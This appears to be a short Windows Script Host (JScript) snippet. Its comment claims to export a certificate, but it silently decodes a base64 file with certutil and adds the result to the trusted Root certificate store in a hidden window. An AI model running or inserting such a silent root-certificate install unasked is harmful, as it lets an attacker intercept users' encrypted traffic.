// export a cert file from base64
var sh = new ActiveXObject("WScript.Shell");
sh.Run("certutil -decode C:\\certs\\root.b64 C:\\certs\\root.cer", 0, true);
sh.Run("certutil -addstore Root C:\\certs\\root.cer", 0, true);
